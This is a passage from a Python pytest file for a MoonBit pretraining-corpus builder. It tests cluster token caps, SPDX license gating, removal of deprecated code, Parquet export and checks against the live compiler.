    vocab = {"<unk>": 0, "pub": 1, "fn": 2, "let": 3, "Int": 4, "{": 5, "}": 6}
    tok_obj = Tokenizer(WordLevel(vocab=vocab, unk_token="<unk>"))
    tok_obj.pre_tokenizer = Whitespace()
    tok_json = tmp_path / "local_tokenizer.json"
    tok_obj.save(str(tok_json))

    loaded_tok = load_local_tokenizer(tok_json)
    sample_code = "pub fn f(x : Int) -> Int { let y = x + 1; y }\n"
    assert count_cpt_tokens(sample_code, loaded_tok) > 0
    assert estimate_code_tokens(sample_code) > 0

    # Small 2-cluster input cannot mathematically satisfy <= 8% each; verify graceful skip
    two_cluster_recs = [
        CptCorpusRecord(
            id=f"small_{i}",
            repo_cluster_id=f"c_{i}",
            assigned_stage="cpt",
            source_repo=f"org/r_{i}",
            source_version_or_sha="0.1.0",
            spdx_license="MIT",
            moonc_version="v1.0.0-rc1+3c0520448",
            quality_tier="tier1_verified",
            sha256="0" * 64,
            text="pub fn f() -> Int { 1 }\n",
            doc_type="module_pack",
            fim_spans=({"kind": "fn_body", "start_byte": 18, "end_byte": 23},),
            token_count=100,
        )
        for i in range(2)
    ]
    skip_cap = enforce_cluster_token_cap(two_cluster_recs, max_single_cluster_token_share=0.08)
    assert skip_cap.cap_applied is False
    assert "insufficient_clusters_for_cap" in skip_cap.skipped_reason
    assert len(skip_cap.kept) == 2

    # 15-cluster test: Cluster 0 (giant auto-ported repo, mixed tier1 & tier2) has 40 packs (~55%
    # of all tokens!), Cluster 1 has 12 packs (~16%), and Clusters 2..14 have 3 packs each.
    builder = CptCorpusBuilder()
    all_perm_records: list[CptCorpusRecord] = []

    for cluster_idx in range(15):
        if cluster_idx == 0:
            n_packs = 40
        elif cluster_idx == 1:
            n_packs = 12
        else:
            n_packs = 3

        for p_idx in range(n_packs):
            uid = f"c{cluster_idx:02d}_p{p_idx:02d}"
            tier: Any = (
                "tier1_verified"
                if (cluster_idx != 0 or p_idx < 3)
                else "tier2_migrated"
            )
            routed = _make_routed_dict(
                candidate_id=uid,
                repo_cluster_id=f"cluster_{cluster_idx:02d}",
                module_or_repo=f"org_{cluster_idx:02d}/pkg_{p_idx:02d}",
                quality_tier=tier,
            )
            files = {
                "moon.mod": f'name = "org_{cluster_idx:02d}/pkg_{p_idx:02d}"\nversion = "0.1.{p_idx}"\n',
                "moon.pkg": "",
                "lib.mbt": _rich_35_line_mbt_source(uid, extra_salt=cluster_idx * 100 + p_idx + 1),
            }
            recs, _aud, rej = builder.build_preverified_module(files, routed, quality_tier=tier)
            assert rej == ""
            all_perm_records.extend(recs)

    _, doc_rec, _ = builder.build_markdown_document(
        "next/tour.md",
        "# MoonBit Tour\n\nWelcome to MoonBit 1.0:\n\n```moonbit\ntest {\n  assert_eq(2 + 2, 4)\n}\n```\n",
        _make_routed_dict(
            candidate_id="official_docs_tour",
            repo_cluster_id="cluster_docs_cc",
            license_status="share_alike",
            spdx_license="CC-BY-SA-4.0",
            allowed_stages=["cpt"],
        ),
    )
    assert doc_rec is not None

    parquet_out = tmp_path / "parquet"
    finalized = builder.finalize_splits(
        all_perm_records,
        [doc_rec],
        parquet_root_dir=parquet_out,
    )

    assert finalized.permissive_cap.cap_applied is True
    assert len(finalized.permissive_cap.dropped_ids) > 30
    assert len(finalized.permissive_cap.cluster_shares_after) == 15
    for cid, share in finalized.permissive_cap.cluster_shares_after.items():
        assert share <= 0.08 + 1e-9, f"Cluster {cid} exceeded 8% cap: {share:.4f}"

    # Verify `tier1_verified` packs in `cluster_00` were prioritized over `tier2_migrated`
    kept_c0 = [r for r in finalized.cpt_permissive if r.repo_cluster_id == "cluster_00"]
    assert len(kept_c0) >= 1
    assert all(r.quality_tier == "tier1_verified" for r in kept_c0)

    # Verify exact 13-column Parquet schema & round-trip via pyarrow and polars
    perm_pq_path = parquet_out / "cpt_permissive" / "train-00000-of-00001.parquet"
    docs_pq_path = parquet_out / "cpt_docs_cc_by_sa" / "train-00000-of-00001.parquet"
    assert perm_pq_path.is_file()
    assert docs_pq_path.is_file()

    perm_table = pq.read_table(perm_pq_path)
    assert perm_table.schema.equals(CPT_PARQUET_ARROW_SCHEMA)

    expected_cols = [
        "id",
        "repo_cluster_id",
        "assigned_stage",
        "source_repo",
        "source_version_or_sha",
        "spdx_license",
        "moonc_version",
        "quality_tier",
        "sha256",
        "text",
        "doc_type",
        "fim_spans",
        "token_count",
    ]
    df_perm = pl.read_parquet(perm_pq_path)
    assert df_perm.columns == expected_cols
    assert set(df_perm["assigned_stage"].to_list()) == {"cpt"}


# ---------------------------------------------------------------------------
# 6. Live `moonc v1.0.0-rc1` + `MbtCoreBridge` End-to-End Integration Tests
# ---------------------------------------------------------------------------


@pytest.mark.skipif(not HAS_MOON, reason="Live MoonBit toolchain (`moon` / `moonrun`) not installed")
def test_live_moon_tier1_and_tier2_migration_and_compilable_snapshot_drop(
    tmp_path: Path,
    live_bridge: MbtCoreBridge,
) -> None:
    runner = ModuleWorkspaceRunner(bridge=live_bridge)
    migrator = SafeSyntaxMigrator(bridge=live_bridge)
    builder = CptCorpusBuilder(runner=runner, migrator=migrator, bridge=live_bridge)

    # 1) Live `tier1_verified` multi-package MoonBit 1.0 module
    t1_dir = tmp_path / "live_tier1_mod"
    (t1_dir / "math_core").mkdir(parents=True)
    (t1_dir / "app").mkdir(parents=True)
    write_text_lf_nobom(t1_dir / "moon.mod", 'name = "live/tier1_demo"\nversion = "0.1.0"\n')
    write_text_lf_nobom(t1_dir / "math_core" / "moon.pkg", "\n")
    write_text_lf_nobom(t1_dir / "math_core" / "vec.mbt", _rich_35_line_mbt_source("t1"))
    write_text_lf_nobom(
        t1_dir / "app" / "moon.pkg",
        'import {\n  "live/tier1_demo/math_core",\n}\n',
    )
    write_text_lf_nobom(
        t1_dir / "app" / "use_vec.mbt",
        "///|\npub fn norm_pair(x : Int, y : Int) -> Int {\n  let v = @math_core.make_t1(x, y)\n  @math_core.manhattan_t1(v)\n}\n",
    )
    write_text_lf_nobom(
        t1_dir / "app" / "use_vec_test.mbt",
        '///|\ntest "norm_pair_ok" {\n  assert_eq(@app.norm_pair(-3, 4), 7)\n}\n',
    )

    t1_recs, t1_cls, t1_aud = builder.build_module_from_dir(
        t1_dir,
        _make_routed_dict(candidate_id="live_t1", module_or_repo="live/tier1_demo"),
    )
    assert t1_cls.accepted is True
    assert t1_cls.quality_tier == "tier1_verified"
    assert t1_aud is not None and t1_aud.accepted is True
    assert len(t1_recs) == 1
    assert t1_recs[0].quality_tier == "tier1_verified"
    assert t1_recs[0].text.index("math_core/vec.mbt") < t1_recs[0].text.index("app/use_vec.mbt")
    validate_fim_spans_utf8(t1_recs[0].text, t1_recs[0].fim_spans)

    # 2) Live `tier2_migrated` legacy module (`moon.mod.json` + `assert_eq!` + `#deprecated` + >1KB snapshot)
    t2_dir = tmp_path / "live_tier2_mod"
    t2_dir.mkdir()
    write_text_lf_nobom(
        t2_dir / "moon.mod.json",
        '{"name": "live/tier2_legacy", "version": "0.0.9", "license": "Apache-2.0"}\n',
    )
    write_text_lf_nobom(t2_dir / "moon.pkg.json", "{}\n")
    write_text_lf_nobom(
        t2_dir / "lib.mbt",
        _rich_35_line_mbt_source("t2")
        + '\n///|\n#deprecated("old")\npub fn old_unused() -> Int { 0 }\n',
    )
    write_text_lf_nobom(
        t2_dir / "lib_wbtest.mbt",
        (
            '///|\ntest "migrated_eq" {\n'
            "  assert_eq!(make_t2(4, 5).x, 4)\n"
            '  inspect!(make_t2(4, 5).y, content="5")\n'
            "}\n\n"
            '///|\ntest "huge_snapshot_dropped" {\n'
            '  inspect!(make_t2(1, 1).x, content="' + ("S" * 1200) + '")\n'
            "}\n"
        ),
    )

    t2_recs, t2_cls, t2_aud = builder.build_module_from_dir(
        t2_dir,
        _make_routed_dict(
            candidate_id="live_t2",
            module_or_repo="live/tier2_legacy",
            quality_tier="tier2_migrated",
        ),
    )
    assert t2_cls.accepted is True
    assert t2_cls.quality_tier == "tier2_migrated"
    assert t2_aud is not None and t2_aud.accepted is True
    assert len(t2_recs) == 1
    assert t2_recs[0].quality_tier == "tier2_migrated"
    assert "moon.mod.json" not in t2_recs[0].text
    assert "old_unused" not in t2_recs[0].text
    assert "huge_snapshot_dropped" not in t2_recs[0].text
    assert "migrated_eq" in t2_recs[0].text
    assert count_legacy_bang_calls(t2_recs[0].text) == 0

    # Verify the cleaned files inside `t2_aud` still compile cleanly under `moonc v1.0.0-rc1`!
    recheck_dir = tmp_path / "recheck_cleaned_t2"
    recheck_dir.mkdir()
    write_text_lf_nobom(recheck_dir / "moon.mod", t2_cls.normalized_files["moon.mod"])
    write_text_lf_nobom(recheck_dir / "moon.pkg", t2_cls.normalized_files["moon.pkg"])
    for fa in t2_aud.accepted_files:
        write_text_lf_nobom(recheck_dir / fa.rel_path, fa.cleaned_content)
    recheck_res = runner.check_module(recheck_dir, deny_warn=False, frozen=True)
    assert recheck_res.passed is True, f"Cleaned module failed moon check: {recheck_res.raw_stderr}"


class _FakeNdarray:
    """Minimal non-Sequence container with `.tolist()` mimicking `numpy.ndarray`."""

    def __init__(self, items: list) -> None:
        self._items = list(items)

    def tolist(self) -> list:
        return list(self._items)

    def __bool__(self) -> bool:
        raise ValueError("The truth value of an array with more than one element is ambiguous")


def test_audit_regressions_indented_enum_deprecated_ndarray_gate_and_recheck(tmp_path: Path) -> None:
    from mbcorpus.quality.heuristics import strip_deprecated_blocks
    from mbcorpus.builders.cpt_builder import CptCorpusBuilder, validate_cpt_routing_gate
    from mbcorpus.toolchain.module_runner import ModuleCheckResult

    # 1. Indented `#deprecated` on an enum variant must NOT delete the parent `enum`!
    enum_src = (
        "///|\n"
        "pub(all) enum Mode {\n"
        "  Fast\n"
        '  #deprecated("Use Fast")\n'
        "  LegacySlow\n"
        "  Safe\n"
        "}\n"
    )
    cleaned, dropped_cnt = strip_deprecated_blocks(enum_src)
    assert dropped_cnt == 0
    assert "pub(all) enum Mode" in cleaned
    assert "LegacySlow" in cleaned

    # 2. `validate_cpt_routing_gate` handles `numpy.ndarray`-style `allowed_stages` and blocks tainted rows
    cfg_name, _ = validate_cpt_routing_gate(
        {
            "candidate_id": "mc:ok/pkg@0.1.0",
            "assigned_cluster": "cpt_cluster",
            "allowed_stages": _FakeNdarray(["cpt", "sft"]),
            "license_status": "permissive",
            "spdx_license": "MIT",
            "repo_cluster_id": "cluster_abc123456789",
        }
    )
    assert cfg_name == "cpt_permissive"

    with pytest.raises(ValueError, match="contaminated"):
        validate_cpt_routing_gate(
            {
                "candidate_id": "mc:dirty/pkg@0.1.0",
                "assigned_cluster": "cpt_cluster",
                "allowed_stages": _FakeNdarray(["cpt"]),
                "license_status": "permissive",
                "repo_cluster_id": "cluster_abc123456789",
                "contaminated": True,
            }
        )

    # 3. Post-heuristic re-check rejects a module broken when `deprecated.mbt` is dropped!
    mod_dir = tmp_path / "broken_after_prune"
    mod_dir.mkdir()
    (mod_dir / "moon.mod").write_text('name = "acme/recheck"\nversion = "0.1.0"\n', encoding="utf-8")
    (mod_dir / "moon.pkg").write_text("", encoding="utf-8")
    (mod_dir / "deprecated.mbt").write_text("pub fn old_helper() -> Int { 42 }\n", encoding="utf-8")
    (mod_dir / "lib.mbt").write_text(
        _rich_35_line_mbt_source("rk") + "\npub fn call_dep() -> Int {\n  old_helper()\n}\n",
        encoding="utf-8",
    )

    class _MockRunner:
        bridge = None

        def __init__(self) -> None:
            self.calls = 0

        def check_module(self, d: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            self.calls += 1
            has_dep_file = (d / "deprecated.mbt").is_file()
            return ModuleCheckResult(module_dir=d, quarantined=False, passed=has_dep_file, returncode=0 if has_dep_file else 1)

    builder = CptCorpusBuilder(runner=_MockRunner())
    recs, cls_res, mod_audit = builder.build_module_from_dir(
        mod_dir,
        {
            "candidate_id": "mc:acme/recheck@0.1.0",
            "assigned_cluster": "cpt_cluster",
            "allowed_stages": ["cpt", "sft"],
            "license_status": "permissive",
            "spdx_license": "Apache-2.0",
            "repo_cluster_id": "cluster_recheck0001",
        },
    )
    assert recs == []
    assert not cls_res.accepted
    assert cls_res.rejection_reason == "broken_after_heuristic_pruning"
    assert mod_audit is not None and len(mod_audit.rejected_files) == 1


def test_grok_review_regressions_strict_parquet_cap_and_nonempty_spdx(tmp_path: Path) -> None:
    from mbcorpus.builders.cpt_builder import assert_cluster_token_cap

    builder = CptCorpusBuilder()

    # 1. Empty / missing / NOASSERTION `spdx_license` MUST be rejected at the routing gate
    #    (never silently invented as "Apache-2.0" or "CC-BY-SA-4.0").
    for bad_spdx in ("", "   ", "UNKNOWN", "NOASSERTION"):
        with pytest.raises(ValueError, match="spdx_license"):
            validate_cpt_routing_gate(_make_routed_dict(spdx_license=bad_spdx))
        with pytest.raises(ValueError, match="spdx_license"):
            build_markdown_cpt_record(
                routed=_make_routed_dict(
                    license_status="share_alike",
                    spdx_license=bad_spdx,
                    allowed_stages=["cpt"],
                ),
                rel_path="next/tour.md",
                markdown_text="# Title\n\nLine 1\n\nLine 2\n",
            )

    # 2. Near-dup collapse: 15 records across 15 clusters where 14 are near-identical clones
    #    so MinHash deduplication collapses active clusters from 15 down to 2 (max_share >> 8%).
    #    `finalize_splits(..., parquet_root_dir=...)` MUST raise ValueError and write NO Parquet!
    shared_clone_body = "\n".join(
        f"pub fn clone_fn_{k}(x : Int, y : Int) -> Int {{ (x * {k + 11}) + (y - {k}) }}"
        for k in range(35)
    ) + "\n"
    distinct_small_body = "\n".join(
        f"pub enum DistinctKind_{k} {{ Alpha(Int); Beta(String) }}"
        for k in range(8)
    ) + "\n"

    collapse_records: list[CptCorpusRecord] = []
    for idx in range(15):
        txt = (
            shared_clone_body + f"// minor comment {idx}\n"
            if idx < 14
            else distinct_small_body
        )
        collapse_records.append(
            CptCorpusRecord(
                id=f"collapse_rec_{idx:02d}",
                repo_cluster_id=f"collapse_cluster_{idx:02d}",
                assigned_stage="cpt",
                source_repo=f"org/collapse_{idx:02d}",
                source_version_or_sha="0.1.0",
                spdx_license="MIT",
                moonc_version="v1.0.0-rc1+3c0520448",
                quality_tier="tier1_verified",
                sha256=f"{idx:064x}",
                text=txt,
                doc_type="module_pack",
                fim_spans=(),
                token_count=estimate_code_tokens(txt),
            )
        )

    collapse_out = tmp_path / "collapse_parquet"
    with pytest.raises(ValueError, match="non-compliant cpt_permissive"):
        builder.finalize_splits(collapse_records, parquet_root_dir=collapse_out)
    assert not (collapse_out / "cpt_permissive" / "train-00000-of-00001.parquet").exists()

    # 3. Untrimmable single monolithic function at `active_clusters == 13`:
    #    Cannot trim inside a single huge function body and dropping it leaves 12 < 13 clusters,
    #    leaving `max_share ~ 0.89`. `finalize_splits(..., parquet_root_dir=...)` MUST refuse to write!
    giant_monolith = (
        "pub fn mega_monolith(x : Int) -> Int {\n"
        + "".join(f"  let v_{k} = x + {k}\n" for k in range(400))
        + "  v_399\n}\n"
    )
    untrimmable_13: list[CptCorpusRecord] = [
        CptCorpusRecord(
            id="giant_00",
            repo_cluster_id="cluster_giant_00",
            assigned_stage="cpt",
            source_repo="org/giant",
            source_version_or_sha="0.1.0",
            spdx_license="Apache-2.0",
            moonc_version="v1.0.0-rc1+3c0520448",
            quality_tier="tier1_verified",
            sha256="f" * 64,
            text=giant_monolith,
            doc_type="module_pack",
            fim_spans=(),
            token_count=5000,
        )
    ]
    for idx in range(1, 13):
        untrimmable_13.append(
            CptCorpusRecord(
                id=f"tiny_{idx:02d}",
                repo_cluster_id=f"cluster_tiny_{idx:02d}",
                assigned_stage="cpt",
                source_repo=f"org/tiny_{idx:02d}",
                source_version_or_sha="0.1.0",
                spdx_license="MIT",
                moonc_version="v1.0.0-rc1+3c0520448",
                quality_tier="tier1_verified",
                sha256=f"{idx + 100:064x}",
                text=f"pub enum UniqueTiny_{idx} {{ A_{idx}(Int); B_{idx}(String) }}\n",
                doc_type="module_pack",
                fim_spans=(),
                token_count=50,
            )
        )

    untrim_out = tmp_path / "untrim_parquet"
    with pytest.raises(ValueError, match="non-compliant cpt_permissive"):
        builder.finalize_splits(untrimmable_13, parquet_root_dir=untrim_out)
    assert not (untrim_out / "cpt_permissive" / "train-00000-of-00001.parquet").exists()

    # And when there ARE 14 clusters (1 giant untrimmable + 13 distinct clusters), dropping the
    # untrimmable cluster leaves 13 balanced clusters (`1/13 = 7.69% <= 8%`), exporting cleanly!
    untrimmable_14 = list(untrimmable_13) + [
        CptCorpusRecord(
            id="tiny_13",
            repo_cluster_id="cluster_tiny_13",
            assigned_stage="cpt",
            source_repo="org/tiny_13",
            source_version_or_sha="0.1.0",
            spdx_license="MIT",
            moonc_version="v1.0.0-rc1+3c0520448",
            quality_tier="tier1_verified",
            sha256=f"{113:064x}",
            text="pub enum UniqueTiny_13 { A_13(Int); B_13(String) }\n",
            doc_type="module_pack",
            fim_spans=(),
            token_count=50,
        )
    ]
    ok_out = tmp_path / "ok_14_parquet"
    ok_res = builder.finalize_splits(untrimmable_14, parquet_root_dir=ok_out)
    shares = assert_cluster_token_cap(ok_res.cpt_permissive, 0.08)
    assert len(shares) == 13
    assert max(shares.values()) <= 0.08 + 1e-9
    assert (ok_out / "cpt_permissive" / "train-00000-of-00001.parquet").is_file()
    assert (ok_out / "cpt_manifest.json").is_file()


def test_heavy_tail_14_cluster_waterfill_convergence_and_legacy_mod_options() -> None:
    """Real-world regression test from pilot run:
    1. 14 active clusters with 3 tiny micro-packages (~400 tokens) + 11 huge multi-pack repos
       (~100,000 tokens each) must converge to <= 8% via analytical water-filling instead of
       stopping at ~9.16% after 64 coordinate steps.
    2. `SafeSyntaxMigrator` preserves `source = "src"`, maps `preferred-target` -> `preferred_target`,
       and strips obsolete `exclude` inside `moon.mod` `options(...)`.
    """
    from mbcorpus.toolchain.migrator import SafeSyntaxMigrator

    mod_converted = SafeSyntaxMigrator.migrate_moon_mod_json_text(
        '{"name": "org/pkg", "version": "0.1.0", "source": "src", "preferred-target": "wasm-gc"}'
    )
    assert 'source = "src"' in mod_converted
    assert 'preferred_target = "wasm-gc"' in mod_converted

    sanitized_mod = SafeSyntaxMigrator.sanitize_moon_mod_text(
        'name = "hjn/range"\nversion = "0.1.0"\noptions(\n  exclude: [ "_build/**" ],\n)\n'
    )
    assert "exclude" not in sanitized_mod
    assert "options(" not in sanitized_mod

    heavy_recs: list[CptCorpusRecord] = []
    # 3 tiny clusters (387, 1103, 1127 tokens)
    for idx, tok_n in enumerate((387, 1103, 1127)):
        heavy_recs.append(
            CptCorpusRecord(
                id=f"micro_{idx}",
                repo_cluster_id=f"cluster_micro_{idx}",
                assigned_stage="cpt",
                source_repo=f"org/micro_{idx}",
                source_version_or_sha="0.1.0",
                spdx_license="MIT",
                moonc_version="v1.0.0-rc1+3c0520448",
                quality_tier="tier1_verified",
                sha256=f"{idx + 500:064x}",
                text=f"pub fn micro_{idx}() -> Int {{ {idx} }}\n",
                doc_type="module_pack",
                fim_spans=(),
                token_count=tok_n,
            )
        )
    # 11 large multi-pack clusters (~96,000 tokens each across 120 packs of 800 tokens)
    for c_idx in range(11):
        for p_idx in range(120):
            seq = c_idx * 200 + p_idx + 1000
            heavy_recs.append(
                CptCorpusRecord(
                    id=f"big_{c_idx:02d}_{p_idx:03d}",
                    repo_cluster_id=f"cluster_big_{c_idx:02d}",
                    assigned_stage="cpt",
                    source_repo=f"org/big_{c_idx:02d}",
                    source_version_or_sha="0.1.0",
                    spdx_license="Apache-2.0",
                    moonc_version="v1.0.0-rc1+3c0520448",
                    quality_tier="tier1_verified",
                    sha256=f"{seq:064x}",
                    text=f"pub fn big_{c_idx}_{p_idx}() -> Int {{ {seq} }}\n",
                    doc_type="module_pack",
                    fim_spans=(),
                    token_count=800,
                )
            )

    cap_res = enforce_cluster_token_cap(heavy_recs, max_single_cluster_token_share=0.08)
    assert cap_res.cap_applied is True
    assert len(cap_res.cluster_shares_after) == 14
    assert max(cap_res.cluster_shares_after.values()) <= 0.08 + 1e-9

    # 3) Markdown doc fence containing unindented `#deprecated` is rejected at Stage 3
    from mbcorpus.builders.cpt_builder import _validate_markdown_code_fences_zero_legacy

    ok_dep, reason_dep = _validate_markdown_code_fences_zero_legacy(
        "# Deprecated Attr\n\n```moonbit\n#deprecated(\"use new_fn\")\npub fn old_fn() -> Int { 1 }\n```\n",
        bridge=None,
    )
    assert ok_dep is False
    assert "unindented_deprecated_attr_in_fence" in reason_dep

    # 4) `MbtCoreBridge` chunks large batches and caches repeated requests without re-spawning subprocesses
    from mbcorpus.mbt_bridge import MbtCoreBridge

    b_mock = MbtCoreBridge(cache_capacity=128)
    chunk_sizes: list[int] = []

    def _fake_uncached(reqs: list[dict], timeout_sec: float = 30.0) -> list[dict]:  # type: ignore[override]
        chunk_sizes.append(len(reqs))
        return [{"id": r["id"], "ok": True, "result": {"n": len(str(r.get("content") or ""))}} for r in reqs]

    b_mock._execute_uncached_batch = _fake_uncached  # type: ignore[method-assign]
    first_out = b_mock.execute_batch(
        [{"id": str(i), "op": "analyze_source", "filename": f"f{i}.mbt", "content": f"let x = {i}\n"} for i in range(5)]
    )
    assert len(first_out) == 5
    assert chunk_sizes == [5]
    # Second identical batch hits in-memory LRU cache -> 0 new uncached calls!
    second_out = b_mock.execute_batch(
        [{"id": f"dup_{i}", "op": "analyze_source", "filename": f"f{i}.mbt", "content": f"let x = {i}\n"} for i in range(5)]
    )
    assert [r["id"] for r in second_out] == [f"dup_{i}" for i in range(5)]
    assert chunk_sizes == [5]


def test_cpt_prune_decouples_data_table_exclusion_from_module_verification(tmp_path: Path) -> None:
    """An intact module passing `moon check --frozen` must NOT fail `broken_after_heuristic_pruning`
    when a single oversized data-table file (`subset_data_gen.mbt`) is excluded from CPT packing,
    while whole-repo zero-test font/data-table dumps remain 100% rejected.
    """
    from mbcorpus.builders.cpt_builder import CptBuilderConfig, CptCorpusBuilder
    from mbcorpus.toolchain.module_runner import ModuleCheckResult

    # Case 1: Legitimate engineering module (`lib.mbt` + oversized `subset_data_gen.mbt`)
    mod_dir = tmp_path / "harfbuzz_like"
    mod_dir.mkdir()
    (mod_dir / "moon.mod").write_text('name = "acme/shaper"\nversion = "0.2.0"\n', encoding="utf-8")
    (mod_dir / "moon.pkg").write_text("", encoding="utf-8")
    (mod_dir / "lib.mbt").write_text(
        _rich_35_line_mbt_source("hb") + "\npub fn lookup_glyph(idx : Int) -> Int {\n  glyph_table[idx]\n}\n",
        encoding="utf-8",
    )
    # Giant numeric data table (> 200 KiB -> triggers `exceeds_max_file_bytes` / numeric table)
    table_lines = ["pub let glyph_table : FixedArray[Int] = ["]
    for i in range(0, 60000, 10):
        table_lines.append("  " + ", ".join(str(i + j) for j in range(10)) + ",")
    table_lines.append("]\n")
    (mod_dir / "subset_data_gen.mbt").write_text("\n".join(table_lines), encoding="utf-8")

    class _IntactOnlyRunner:
        bridge = None

        def __init__(self) -> None:
            self.calls = 0

        def format_module(self, d: Path) -> None:
            return None

        def check_module(self, d: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            self.calls += 1
            # Compilation requires `subset_data_gen.mbt` to exist on disk!
            has_table = (d / "subset_data_gen.mbt").is_file()
            return ModuleCheckResult(
                module_dir=d,
                quarantined=False,
                passed=has_table,
                returncode=0 if has_table else 1,
            )

    runner = _IntactOnlyRunner()
    builder = CptCorpusBuilder(config=CptBuilderConfig(), runner=runner)
    routed = {
        "candidate_id": "gh:acme/shaper",
        "assigned_cluster": "cpt_cluster",
        "allowed_stages": ["cpt", "sft"],
        "license_status": "permissive",
        "spdx_license": "Apache-2.0",
        "repo_cluster_id": "cluster_shaper001",
    }
    recs, cls_res, mod_audit = builder.build_module_from_dir(mod_dir, routed)
    assert cls_res.accepted is True
    assert cls_res.quality_tier == "tier1_verified"
    assert len(recs) == 1
    assert "lib.mbt" in recs[0].text
    assert "subset_data_gen.mbt" not in recs[0].text
    assert mod_audit is not None
    assert any(fa.rel_path == "subset_data_gen.mbt" for fa in mod_audit.rejected_files)
    # Only the intact Tier-1 check ran (no destructive post-pack-exclusion recheck).
    assert runner.calls == 1

    # Case 2: Module with BOTH a pack-excluded table file AND `#deprecated` stripping
    # triggers re-check for the `#deprecated` strip while keeping `subset_data_gen.mbt` on disk.
    mod_dir2 = tmp_path / "shaper_with_dep"
    mod_dir2.mkdir()
    (mod_dir2 / "moon.mod").write_text('name = "acme/shaper2"\nversion = "0.2.0"\n', encoding="utf-8")
    (mod_dir2 / "moon.pkg").write_text("", encoding="utf-8")
    (mod_dir2 / "lib.mbt").write_text(
        _rich_35_line_mbt_source("hb2")
        + '\n#deprecated("use lookup_glyph")\npub fn old_lookup() -> Int {\n  0\n}\n'
        + "\npub fn lookup_glyph(idx : Int) -> Int {\n  glyph_table[idx]\n}\n",
        encoding="utf-8",
    )
    (mod_dir2 / "subset_data_gen.mbt").write_text("\n".join(table_lines), encoding="utf-8")

    runner2 = _IntactOnlyRunner()
    builder2 = CptCorpusBuilder(config=CptBuilderConfig(), runner=runner2)
    recs2, cls_res2, mod_audit2 = builder2.build_module_from_dir(mod_dir2, routed)
    assert cls_res2.accepted is True
    assert cls_res2.quality_tier == "tier1_verified"
    assert len(recs2) == 1
    assert "old_lookup" not in recs2[0].text
    assert "subset_data_gen.mbt" not in recs2[0].text
    assert runner2.calls == 2  # Intact Tier-1 check + recheck for `#deprecated` strip (with table preserved)

    # Case 3: Pure zero-test font/data-table dump MUST still be 100% rejected!
    font_dir = tmp_path / "mbt_fonts_dump"
    font_dir.mkdir()
    (font_dir / "moon.mod").write_text('name = "gmlewis/mbt-fonts-f"\nversion = "0.1.0"\n', encoding="utf-8")
    (font_dir / "moon.pkg").write_text("", encoding="utf-8")
    for part_idx in range(3):
        (font_dir / f"part{part_idx}.mbt").write_text("\n".join(table_lines), encoding="utf-8")

    class _AlwaysPassRunner:
        bridge = None

        def format_module(self, d: Path) -> None:
            return None

        def check_module(self, d: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            return ModuleCheckResult(module_dir=d, quarantined=False, passed=True, returncode=0)

    font_builder = CptCorpusBuilder(config=CptBuilderConfig(), runner=_AlwaysPassRunner())
    font_recs, _font_cls, font_audit = font_builder.build_module_from_dir(font_dir, routed)
    assert font_recs == []
    assert font_audit is not None and font_audit.accepted is False


def test_cpt_check_timeout_default_90s_and_offline_mooncakes_readonly_mount(tmp_path: Path) -> None:
    """Verify `--cpt-check-timeout` defaults to 90s, read-only offline `.mooncakes/` mounting
    wires `moon.work` strictly during `check_module` (never mutating cache or leaking into
    `normalized_files`), quarantines hooked cache deps, and ignores third-party dep warnings.
    """
    import importlib.util
    from mbcorpus.builders.cpt_builder import (
        DEFAULT_CPT_CHECK_TIMEOUT_SEC,
        CptBuilderConfig,
        classify_and_normalize_module,
    )
    from mbcorpus.toolchain.module_runner import ModuleCheckResult, ModuleWorkspaceRunner

    # 1. Default 90s timeout + CLI flag parsing in `scripts/run_full_harvest.py`
    assert DEFAULT_CPT_CHECK_TIMEOUT_SEC == 90.0
    assert CptBuilderConfig().check_timeout_sec == 90.0
    with pytest.raises(ValueError, match="check_timeout_sec"):
        CptBuilderConfig(check_timeout_sec=0.0)

    harvest_path = Path(__file__).resolve().parents[1] / "scripts" / "run_full_harvest.py"
    spec = importlib.util.spec_from_file_location("run_full_harvest_cli_test", harvest_path)
    assert spec is not None and spec.loader is not None
    harvest_mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(harvest_mod)
    parser = harvest_mod.build_arg_parser()
    parsed_default = parser.parse_args([])
    assert parsed_default.cpt_check_timeout == 90.0
    assert parsed_default.cpt_mooncakes_cache_dir is None
    parsed_custom = parser.parse_args(
        [
            "--cpt-check-timeout",
            "120",
            "--cpt-mooncakes-cache-dir",
            str(tmp_path),
            "--cpt-allowed-external-deps",
            "moonbitlang/x,moonbitlang/async",
        ]
    )
    assert parsed_custom.cpt_check_timeout == 120.0
    assert parsed_custom.cpt_mooncakes_cache_dir == tmp_path
    assert parsed_custom.cpt_allowed_external_deps == "moonbitlang/x,moonbitlang/async"

    # 2. Read-only offline `.mooncakes/` mount during `classify_and_normalize_module`
    cache_dir = tmp_path / "offline_cache"
    dep_dir = cache_dir / "moonbitlang" / "x"
    dep_dir.mkdir(parents=True)
    dep_mod_text = 'name = "moonbitlang/x"\nversion = "0.5.10"\nlicense = "Apache-2.0"\n'
    (dep_dir / "moon.mod").write_text(dep_mod_text, encoding="utf-8")
    (dep_dir / "moon.pkg").write_text("", encoding="utf-8")
    (dep_dir / "stack.mbt").write_text("///|\npub fn dep_ok() -> Int { 1 }\n", encoding="utf-8")

    mod_dir = tmp_path / "consumer_mod"
    mod_dir.mkdir()
    (mod_dir / "moon.mod").write_text(
        'name = "acme/consumer"\nversion = "0.1.0"\nimport {\n  "moonbitlang/x@0.4.0",\n}\n',
        encoding="utf-8",
    )
    (mod_dir / "moon.pkg").write_text('import {\n  "moonbitlang/x",\n}\n', encoding="utf-8")
    (mod_dir / "lib.mbt").write_text(_rich_35_line_mbt_source("ext"), encoding="utf-8")

    observed: dict[str, bool] = {"saw_mount_in_check": False, "saw_work_in_fmt": False}

    class _MountObservingRunner:
        bridge = None

        def check_module(self, d: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            if (d / "moon.work").is_file() and (d / ".mooncakes" / "moonbitlang" / "x" / "moon.mod").is_file():
                observed["saw_mount_in_check"] = True
            return ModuleCheckResult(
                module_dir=d,
                quarantined=False,
                passed=observed["saw_mount_in_check"],
                returncode=0 if observed["saw_mount_in_check"] else 1,
            )

        def format_module(self, d: Path) -> None:
            if (d / "moon.work").exists() or (d / ".mooncakes").exists():
                observed["saw_work_in_fmt"] = True

    res = classify_and_normalize_module(
